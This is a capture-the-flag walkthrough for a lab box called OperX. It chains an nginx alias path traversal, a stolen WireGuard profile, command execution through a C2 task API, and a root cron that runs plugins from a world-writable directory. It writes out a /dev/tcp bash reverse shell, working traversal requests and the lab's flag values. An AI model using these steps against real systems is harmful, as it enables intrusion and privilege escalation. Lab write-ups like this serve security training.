![cover](images/operx/cover.jpg)

## Overview

OperX is a two stage machine: a NetWatch DoH box with an nginx alias traversal entry, and behind it a WireGuard pivot into an internal network running the OperX C2 teamserver. The chain is alias traversal into config disclosure, a stolen operator VPN profile, a slow scan through nested tunnels, and a C2 task API that runs commands as the red-op user. Root is a world writable plugin directory that a root cron executes every minute.

## Recon and foothold: alias traversal into the DoH config

```bash
$ nmap -Pn -p- --min-rate 2000 -T4 10.10.102.214
PORT    STATE SERVICE
443/tcp open  https
$ curl -sk --path-as-is "https://10.10.102.214/metrics../"
$ curl -sk --path-as-is "https://10.10.102.214/metrics../config/doh-server.conf"
$ curl -sk --path-as-is "https://10.10.102.214/metrics../vpn/operator1.conf" -o operator1.conf
```

The nginx config has a trailing slash location/alias mismatch. The relative form of the traversal works while the absolute form does not, because the traversal is relative to the alias parent. The config discloses the DoH setup and, more importantly, a WireGuard operator profile.

## Enumeration: the WireGuard pivot

Bringing the stolen profile up puts you inside 10.250.40.0/24 as 10.250.40.2. The internal .1 runs the OperX C2 teamserver. Nested WireGuard tunnels eat high rate scan packets, so the C2 port only appears at slow scan speeds:

```bash
$ sudo wg-quick up ./operator1.conf
$ nmap -Pn -p- --min-rate 400 --max-retries 3 10.250.40.1
PORT     STATE SERVICE
22/tcp   open  ssh
443/tcp  open  https
40056/tcp open  unknown
$ curl -s http://10.250.40.1:40056/debug/sessions
eabe886c94dad8b2ed49914400019bfa669d551090f67fbc53bbed8fc3cdeb23
```

## Foothold: RCE through the C2 task API

The teamserver is a Flask app running as root. The debug endpoint leaks the beacon token, and the task API runs a command on session 1:

```bash
$ curl -s http://10.250.40.1:40056/session/1/task \
  -H "X-Operator-Token: eabe886c..." \
  -H "Content-Type: application/json" -d '{"cmd":"id"}'
$ curl -s http://10.250.40.1:40056/session/1/task \
  -H "X-Operator-Token: eabe886c..." \
  -H "Content-Type: application/json" \
  -d '{"cmd":"bash -c \"bash -i >& /dev/tcp/10.250.40.2:4444 0>&1\""}'
$ nc -lvnp 4444
$ python3 -c 'import pty; pty.spawn("/bin/bash")'   # then stty raw -echo
red-op@op-jumpbox:~$ cat user.txt
nestcon{operx_user_7684af15c1c1}
```

## Privilege escalation: the plugin cron

/opt/teamserver/plugins/ is world writable, and root's crontab executes every *.py in it each minute via /opt/teamserver/scripts/run_plugins.py, an importlib exec_module loop. Dropping a plugin that reads the root flag is the whole privesc:

```bash
$ cat > /opt/teamserver/plugins/r00t.py << 'PYEOF'
import subprocess
subprocess.run("cp /root/root.txt /tmp/rf; chmod 777 /tmp/rf", shell=True)
PYEOF
$ sleep 65
$ cat /tmp/rf
nestcon{operx_root_26df5aaadd55}
```

There is also an HTTP plugin install endpoint behind an operator key from the teamserver config, which holds database credentials on top of everything else. Gotchas: wg-quick rejects dashed config filenames, copy them to /etc/wireguard first, and the box can go dark platform side, so retry the spawn rather than assuming the box is down.
